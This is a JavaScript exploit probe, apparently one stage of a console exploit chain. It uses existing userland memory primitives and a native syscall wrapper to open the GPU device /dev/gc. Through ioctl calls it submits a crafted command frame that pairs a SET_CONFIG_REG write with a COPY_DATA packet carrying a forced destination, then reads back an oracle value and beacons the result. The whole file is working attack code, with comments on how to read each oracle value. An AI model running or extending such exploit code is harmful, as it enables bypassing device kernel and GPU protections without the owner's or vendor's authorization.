// probe305 — SET and COPY inside ONE 11-dword frame block.
// Handler 0x8096a540 assembles [IB1 (data[0x30..0x3c])][raw3 (data[0x04..0x0c])]
// [IB2 (data[0x10..0x1c])] into one submitted buffer, so a config write in IB1
// executes before the follow-up packet in raw3/IB2.
//   IB1  = SET_CONFIG_REG 0x28ed = 0x64de0005
//   raw3 = NOP, COPY_DATA header, control
//   IB2  = src 0x28ed, dst 0x226e   (dst hi dword is the forced one)
// Then 0x40108129 reads the oracle.
//   pt=0x64de0005 -> SET + follow-up work in one stream (chain is viable)
//   pt=0x5        -> IB1 is not executed / ordering differs
//   pt=0xff00000  -> SET executed but the stream stopped before the COPY
globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131;
let P = 0, F = 0, ro = 0, fd = -1, fr = -2, rd = -2, pt = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function combo(reg, value, src) {
  zero(F);
  // IB1: SET_CONFIG_REG
  write32(F + 0x30, 0xc0016800);
  write32(F + 0x34, reg - 0x2000);
  write32(F + 0x38, value);
  write32(F + 0x3c, 0);
  // raw3: NOP + COPY_DATA header + control
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00000000);
  // IB2: src, src_hi, dst, dst_hi(forced)
  write32(F + 0x10, src);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); ro = malloc(16);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  combo(0x28ed, 0x64de0005, 0x28ed);
  return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'combo' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  fr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  rd = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
  pt = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P305', `fd=${fd}|combo=${fr}|read=${rd}|pt=${h(pt)}|e${e}`);
}
